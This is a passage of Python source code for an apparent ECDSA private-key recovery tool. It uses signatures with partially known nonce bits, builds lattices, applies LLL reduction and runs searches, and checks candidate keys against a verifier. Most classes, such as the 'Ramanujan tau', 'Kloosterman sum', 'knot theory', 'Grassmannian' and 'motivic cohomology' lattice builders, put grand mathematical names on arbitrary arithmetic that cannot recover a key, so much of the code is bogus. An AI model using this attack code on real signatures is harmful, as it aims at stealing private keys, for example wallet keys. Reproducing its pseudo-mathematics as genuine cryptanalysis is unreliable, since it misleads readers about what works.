                for kv in [known_val, (-known_val) % N]:
                    tasks.append((i, j, kv))
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            results = list(executor.map(solve_pair, tasks))
        for result in results:
            if result:
                return result
        return None

    @staticmethod
    def parallel_solve_all_methods(solver, signatures, mask, known_val, max_workers=None):
        import multiprocessing, time
        if not signatures or len(signatures) < 2:
            return None
        if max_workers is None:
            max_workers = max(1, multiprocessing.cpu_count() // 2)
        def solve_method(args):
            method_name, sigs, m, kv = args
            try:
                if method_name == "SpectreKey":
                    return solver.SpectreKey(sigs[:2], m, kv)
                elif method_name == "universal":
                    return FinalComprehensiveLatticeSolvers.solve_universal(solver, sigs[:2], m, kv, 60)
                elif method_name == "search":
                    return FinalComprehensiveLatticeSolvers.solve_comprehensive_search(solver, sigs[:2], m, kv, 60)
                elif method_name == "math":
                    return FinalComprehensiveLatticeSolvers.solve_comprehensive_math(solver, sigs[:2], m, kv, 60)
            except Exception:
                return None
        methods = ["SpectreKey", "universal", "search", "math"]
        tasks = []
        for method in methods:
            for kv in [known_val, (-known_val) % N]:
                tasks.append((method, signatures, mask, kv))
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            results = list(executor.map(solve_method, tasks))
        for result in results:
            if result:
                return result
        return None

class IncrementalSolverEngine:
    @staticmethod
    def incremental_solve(solver, signatures, mask, known_val, max_phases=5):
        if not signatures or len(signatures) < 2:
            return None
        known_bits = bin(mask).count('1')
        phases = [
            ("direct", lambda: IncrementalSolverEngine._direct_solve(solver, signatures, mask, known_val)),
            ("lattice_simple", lambda: IncrementalSolverEngine._lattice_simple(solver, signatures, mask, known_val)),
            ("search", lambda: IncrementalSolverEngine._search_solve(solver, signatures, mask, known_val)),
            ("lattice_advanced", lambda: IncrementalSolverEngine._lattice_advanced(solver, signatures, mask, known_val)),
            ("comprehensive", lambda: IncrementalSolverEngine._comprehensive_solve(solver, signatures, mask, known_val)),
        ]
        for phase_idx in range(min(max_phases, len(phases))):
            phase_name, phase_func = phases[phase_idx]
            try:
                result = phase_func()
                if result:
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def _direct_solve(solver, signatures, mask, known_val):
        for kv in [known_val, (-known_val) % N]:
            result = solver.SpectreKey(signatures[:2], mask, kv)
            if result:
                return result
        return None

    @staticmethod
    def _lattice_simple(solver, signatures, mask, known_val):
        s1, s2 = signatures[:2]
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        for dim in [30, 50, 80]:
            try:
                M = AdvancedLatticeConstructor.build_ntru_ecdsa_lattice(
                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound
                )
                LLL.reduction(M)
                for i in range(min(dim, 20)):
                    for j in range(min(dim, 10)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=signatures[0], full_k=None):
                            return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def _search_solve(solver, signatures, mask, known_val):
        s1, s2 = signatures[:2]
        for method in [ExtendedSearchEngineV2.hill_climbing_search, ExtendedSearchEngineV2.simulated_annealing_search]:
            try:
                result = method(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, signatures[:2])
                if result:
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def _lattice_advanced(solver, signatures, mask, known_val):
        return FinalComprehensiveLatticeSolvers.solve_universal(solver, signatures[:2], mask, known_val, 120)

    @staticmethod
    def _comprehensive_solve(solver, signatures, mask, known_val):
        return FinalComprehensiveLatticeSolvers.solve_universal_all(solver, signatures[:2], mask, known_val, 300)

class MachineLearningInspiredSolver:
    @staticmethod
    def gradient_boosting_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, n_estimators=50):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        current = base
        residuals = objective(current)
        learning_rate = 0.1
        for _ in range(n_estimators):
            if residuals == 0:
                break
            gradient = residuals
            step = -learning_rate * gradient
            current = (current + int(step)) % N_val
            residuals = objective(current)
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        if residuals < 10:
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

    @staticmethod
    def neural_network_inspired_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, layers=3):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        neurons = [d_approx]
        for layer in range(layers):
            new_neurons = []
            for neuron in neurons:
                for weight in [delta_r, delta_z, (delta_r + delta_z) % N_val]:
                    activation = (neuron * weight) % N_val
                    new_neurons.append(activation)
                    if verifier.check_key(activation, sig=cluster[0], full_k=None):
                        return activation
            neurons = new_neurons[:100]
        for neuron in neurons:
            if verifier.check_key(neuron, sig=cluster[0], full_k=None):
                return neuron
        return None

    @staticmethod
    def decision_tree_inspired_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, depth=8):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        def tree_search(node, depth, best, best_score):
            if depth == 0:
                return best
            score = objective(node)
            if score < best_score:
                best_score = score
                best = node
                if score == 0 and verifier.check_key(best, sig=cluster[0], full_k=None):
                    return best
            for step in [N_val // 10, N_val // 100, N_val // 1000, 10000]:
                for direction in [-1, 1]:
                    child = (node + direction * step) % N_val
                    result = tree_search(child, depth - 1, best, best_score)
                    if result and verifier.check_key(result, sig=cluster[0], full_k=None):
                        return result
            return best
        return tree_search(d_approx, depth, d_approx, objective(d_approx))

class FinalMathematicalEngines:
    @staticmethod
    def dedekind_eta_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tau = complex(0.5, math.sqrt(3) / 2)
        eta = 0
        for n in range(-10, 11):
            q = math.e ** (2j * math.pi * tau * n)
            eta += q * ((-1) ** n) if n % 2 == 1 else q
        eta_approx = int(abs(eta) * d_approx) % N_val
        candidates = [eta_approx, (d_approx + eta_approx) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def modular_j_invariant_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tau = complex(0.5, math.sqrt(3) / 2)
        q = math.e ** (2j * math.pi * tau)
        j = 1 / q + 744 + 196884 * q
        j_approx = int(abs(j) * 1000) % N_val
        candidates = [j_approx, (d_approx + j_approx) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def ramanujan_tau_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        q = 0.1
        delta = q
        for n in range(2, 20):
            ramanujan_sum = sum(d ** 11 for d in range(1, n+1) if n % d == 0)
            delta += ramanujan_sum * (q ** n)
        tau_approx = int(abs(delta) * d_approx) % N_val
        candidates = [tau_approx, (d_approx + tau_approx) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def sieve_methods_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sieve = [True] * 1000
        sieve[0] = sieve[1] = False
        for i in range(2, int(1000 ** 0.5) + 1):
            if sieve[i]:
                for j in range(i * i, 1000, i):
                    sieve[j] = False
        primes = [i for i, is_prime in enumerate(sieve) if is_prime]
        candidates = [d_approx]
        for p in primes[:50]:
            candidates.append((d_approx + p) % N_val)
            candidates.append((d_approx * p) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def mobius_inversion_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def mobius(n):
            if n == 1:
                return 1
            p_count = 0
            d = 2
            while d * d <= n:
                if n % d == 0:
                    n //= d
                    p_count += 1
                    if n % d == 0:
                        return 0
                d += 1
            if n > 1:
                p_count += 1
            return -1 if p_count % 2 else 1
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        inverted = 0
        for d in range(1, 100):
            mu = mobius(d)
            if mu != 0:
                term = (d_approx // d) * mu if d_approx % d == 0 else 0
                inverted = (inverted + term) % N_val
        candidates = [inverted, (d_approx + inverted) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def dirichlet_convolution_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def divisor_sum(n):
            return sum(d for d in range(1, n + 1) if n % d == 0)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        conv = 0
        for n in range(1, 50):
            for d in range(1, n + 1):
                if n % d == 0:
                    conv = (conv + d_approx * divisor_sum(n // d)) % N_val
        candidates = [conv, (d_approx + conv) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def legendre_symbol_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sum_legendre = 0
        for a in range(1, 100):
            for p in [3, 5, 7, 11, 13, 17, 19, 23, 29, 31]:
                if p >= N_val:
                    continue
                legendre = pow(a, (p - 1) // 2, p)
                if legendre == p - 1:
                    legendre = -1
                sum_legendre = (sum_legendre + legendre * a) % N_val
        candidates = [(d_approx + sum_legendre) % N_val, sum_legendre]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def jacobi_symbol_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def jacobi(a, n):
            if a == 0:
                return 0
            if a == 1:
                return 1
            if a < 0:
                return jacobi(-a, n) * ((-1) ** ((n - 1) // 2))
            if a % 2 == 0:
                return jacobi(a // 2, n) * ((-1) ** ((n * n - 1) // 8))
            return jacobi(n % a, a) * ((-1) ** ((a - 1) * (n - 1) // 4))
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sum_jacobi = 0
        for a in range(1, 50):
            for n in range(3, 100, 2):
                sum_jacobi = (sum_jacobi + jacobi(a, n) * a) % N_val
        candidates = [(d_approx + sum_jacobi) % N_val, sum_jacobi]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def kronecker_symbol_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sum_kronecker = 0
        for a in range(1, 50):
            for n in range(-20, 21):
                if n == 0:
                    continue
                sign = 1 if n > 0 else -1
                abs_n = abs(n)
                kronecker = sign if a % abs_n == 0 or (a % abs_n) ** 2 % abs_n == 1 else -sign
                sum_kronecker = (sum_kronecker + kronecker * a) % N_val
        candidates = [(d_approx + sum_kronecker) % N_val, sum_kronecker]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def gauss_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        gauss_sums = []
        for p in [3, 5, 7, 11, 13, 17, 19, 23]:
            if p >= N_val:
                continue
            gauss = 0
            for a in range(p):
                legendre = pow(a, (p - 1) // 2, p)
                if legendre == p - 1:
                    legendre = -1
                angle = 2 * math.pi * a / p
                gauss += legendre * complex(math.cos(angle), math.sin(angle))
            gauss_sums.append(int(abs(gauss)) % N_val)
        combined = sum(gauss_sums) % N_val
        candidates = [(d_approx + combined) % N_val, combined]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def kloosterman_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        kloosterman_sums = []
        for p in [5, 7, 11, 13, 17]:
            if p >= N_val:
                continue
            for a in range(1, min(p, 5)):
                kloosterman = 0
                for x in range(1, p):
                    try:
                        inv_x = pow(x, -1, p)
                        angle1 = 2 * math.pi * a * x / p
                        angle2 = 2 * math.pi * inv_x / p
                        kloosterman += complex(math.cos(angle1), math.sin(angle1)) * complex(math.cos(angle2), math.sin(angle2))
                    except Exception:
                        continue
                kloosterman_sums.append(int(abs(kloosterman)) % N_val)
        combined = sum(kloosterman_sums) % N_val if kloosterman_sums else 0
        candidates = [(d_approx + combined) % N_val, combined]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def salie_sum_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        salie_sums = []
        for p in [5, 7, 11, 13]:
            if p >= N_val:
                continue
            for a in range(1, min(p, 5)):
                salie = 0
                for x in range(1, p):
                    try:
                        inv_x = pow(x, -1, p)
                        legendre = pow(x, (p - 1) // 2, p)
                        if legendre == p - 1:
                            legendre = -1
                        angle = 2 * math.pi * (a * x + inv_x) / p
                        salie += legendre * complex(math.cos(angle), math.sin(angle))
                    except Exception:
                        continue
                salie_sums.append(int(abs(salie)) % N_val)
        combined = sum(salie_sums) % N_val if salie_sums else 0
        candidates = [(d_approx + combined) % N_val, combined]
        return list(set(c for c in candidates if 0 < c < N_val))

class FinalAdvancedLatticeConstructors:
    @staticmethod
    def build_symmetric_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def permutation_matrix(n, perm):
            P = [[0]*n for _ in range(n)]
            for i, p in enumerate(perm):
                P[i][p] = 1
            return P
        perm = list(range(dim))
        import random
        random.seed(42)
        random.shuffle(perm)
        P = permutation_matrix(dim, perm)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if P[i][j] == 1 and i != j:
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_alternating_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i % 2 == 0 and i + 2 < dim:
                M[i, i + 2] = int(delta_z * scale)
            elif i % 2 == 1 and i > 2:
                M[i, i - 2] = int(delta_z * scale)
        return M

    @staticmethod
    def build_dihedral_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            rotation = (i % (dim - 1)) + 1
            if rotation != i:
                M[i, rotation] = int(delta_z * scale)
            reflection = ((dim - 1) - (i % (dim - 1))) + 1
            if reflection > 0 and reflection < dim and reflection != i:
                M[i, reflection] = int(delta_r * scale)
        return M

    @staticmethod
    def build_cyclic_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        generator = 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            next_elem = ((i - 1 + generator) % (dim - 1)) + 1
            if next_elem > 0 and next_elem < dim and next_elem != i:
                M[i, next_elem] = int(delta_z * scale)
        return M

    @staticmethod
    def build_lie_algebra_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        rank = int((dim - 1) ** 0.5)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            row = (i - 1) // max(rank, 1)
            col = (i - 1) % max(rank, 1)
            if col + 1 < rank:
                e_pos = row * rank + col + 1 + 1
                if e_pos < dim and e_pos != i:
                    M[i, e_pos] = int(delta_z * scale)
            if row + 1 < rank:
                f_pos = (row + 1) * rank + col + 1
                if f_pos < dim and f_pos != i:
                    M[i, f_pos] = int(delta_r * scale)
        return M

    @staticmethod
    def build_root_system_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        roots = []
        for i in range(dim - 1):
            root = [0] * (dim - 1)
            root[i] = 1
            if i + 1 < dim - 1:
                root[i + 1] = -1
            roots.append(root)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i - 1 < len(roots):
                for j, coeff in enumerate(roots[i - 1]):
                    pos = j + 1
                    if pos > 0 and pos < dim and pos != i and coeff != 0:
                        M[i, pos] = int(delta_z * scale * coeff)
        return M

    @staticmethod
    def build_coxeter_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        coxeter_number = dim - 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i + 1 < dim and i != i + 1:
                M[i, i + 1] = int(delta_z * scale * 3)
            if i > 1 and i != i - 1:
                M[i, i - 1] = int(delta_z * scale * 3)
        exponents = list(range(1, coxeter_number + 1))
        for i in range(1, min(len(exponents) + 1, dim)):
            M[i, i] = int(M[i, i]) * exponents[i - 1]
        return M

    @staticmethod
    def build_weyl_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            simple_reflection = ((dim - 1) - (i % (dim - 1))) + 1
            if simple_reflection > 0 and simple_reflection < dim and simple_reflection != i:
                M[i, simple_reflection] = int(delta_z * scale)
            if i + 1 < dim and i % 2 == 1:
                M[i, i + 1] = int(delta_r * scale)
        return M

    @staticmethod
    def build_braid_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n_strands = min(dim - 1, 10)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            strand = (i - 1) % max(n_strands, 1)
            if strand + 1 < n_strands:
                crossing = ((i - 1) // n_strands) * n_strands + strand + 1 + 1
                if crossing < dim and crossing != i:
                    M[i, crossing] = int(delta_z * scale)
            if strand > 0:
                inverse = ((i - 1) // n_strands) * n_strands + strand - 1 + 1
                if inverse > 0 and inverse < dim and inverse != i:
                    M[i, inverse] = int(-delta_z * scale)
        return M

    @staticmethod
    def build_knot_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        crossing_signs = [1, -1, 1, -1, 1, -1]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            crossing_idx = (i - 1) % len(crossing_signs)
            over = i + 1
            under = i + 2
            sign = crossing_signs[crossing_idx]
            if over < dim and over != i:
                M[i, over] = int(sign * delta_z * scale)
            if under < dim and under != i and under != over:
                M[i, under] = int(-sign * delta_r * scale)
        return M

    @staticmethod
    def build_temperley_lieb_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        d_param = 2
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i % 2 == 1 and i + 1 < dim:
                M[i, i + 1] = int(delta_z * scale)
                M[i + 1, i] = int(delta_z * scale) if i + 1 < dim else 0
            if i + 2 < dim:
                M[i, i + 2] = int(d_param * delta_r * scale) if (i - 1) % 2 == 0 else 0
        return M

class FinalComprehensiveEngines:
    @staticmethod
    def build_torus_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n_dims = 2
        size_per_dim = int((dim - 1) ** (1.0 / n_dims)) + 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            coords = []
            temp = i - 1
            for _ in range(n_dims):
                coords.append(temp % size_per_dim)
                temp //= size_per_dim
            for d in range(n_dims):
                neighbor_coords = list(coords)
                neighbor_coords[d] = (neighbor_coords[d] + 1) % size_per_dim
                neighbor_idx = 0
                for dd in range(n_dims):
                    neighbor_idx = neighbor_idx * size_per_dim + neighbor_coords[dd]
                neighbor_idx += 1
                if neighbor_idx < dim and neighbor_idx > 0 and neighbor_idx != i:
                    M[i, neighbor_idx] = int(delta_z * scale)
        return M

    @staticmethod
    def build_sphere_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            phi = math.acos(1 - 2 * (i / dim))
            theta = math.pi * (1 + 5 ** 0.5) * i
            x = int(math.sin(phi) * math.cos(theta) * dim) % dim
            y = int(math.sin(phi) * math.sin(theta) * dim) % dim
            z = int(math.cos(phi) * dim) % dim
            for coord in [x, y, z]:
                if coord > 0 and coord < dim and coord != i:
                    M[i, coord] = int(delta_z * scale)
        return M

    @staticmethod
    def build_projective_space_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        field_size = int((dim - 1) ** 0.5)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    i_coords = ((i - 1) // max(field_size, 1), (i - 1) % max(field_size, 1))
                    j_coords = ((j - 1) // max(field_size, 1), (j - 1) % max(field_size, 1))
                    cross = (i_coords[0] * j_coords[1] - i_coords[1] * j_coords[0]) % max(field_size, 1)
                    if cross == 0 and i != j:
                        M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_grassmannian_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        k = 2
        n = min(dim - 1, 10)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            subset_idx = (i - 1) % n
            for j in range(k):
                elem = (subset_idx + j) % n + 1
                if elem < dim and elem != i:
                    M[i, elem] = int(delta_z * scale)
        return M

    @staticmethod
    def build_flag_variety_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i < dim // 2:
                for j in range(i + 1, dim // 2):
                    if j != i and j < dim:
                        M[i, j] = int(delta_z * scale)
            else:
                for j in range(dim // 2, i):
                    if j != i and j > 0:
                        M[i, j] = int(delta_r * scale)
        return M

    @staticmethod
    def build_schubert_variety_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        partition = [dim // 2, dim // 3, dim // 4]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            part_idx = (i - 1) % len(partition)
            for j in range(partition[part_idx]):
                pos = (i + j) % (dim - 1) + 1
                if pos < dim and pos != i:
                    M[i, pos] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cohomology_ring_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        degrees = [1, 2, 3, 4]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            degree = degrees[(i - 1) % len(degrees)]
            cup_product = (i + degree) % (dim - 1) + 1
            if cup_product < dim and cup_product != i:
                M[i, cup_product] = int(delta_z * scale)
        return M

    @staticmethod
    def build_chow_ring_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        codimensions = list(range(1, min(dim, 10)))
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            codim = codimensions[(i - 1) % len(codimensions)]
            intersect = (i + codim) % (dim - 1) + 1
            if intersect < dim and intersect != i:
                M[i, intersect] = int(delta_z * scale)
        return M

    @staticmethod
    def build_k_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            virtual = (2 * i) % (dim - 1) + 1
            if virtual < dim and virtual != i:
                M[i, virtual] = int(delta_z * scale)
            dual = (dim - i) % (dim - 1) + 1
            if dual > 0 and dual < dim and dual != i and dual != virtual:
                M[i, dual] = int(-delta_z * scale)
        return M

    @staticmethod
    def build_motivic_cohomology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        weights = list(range(4))
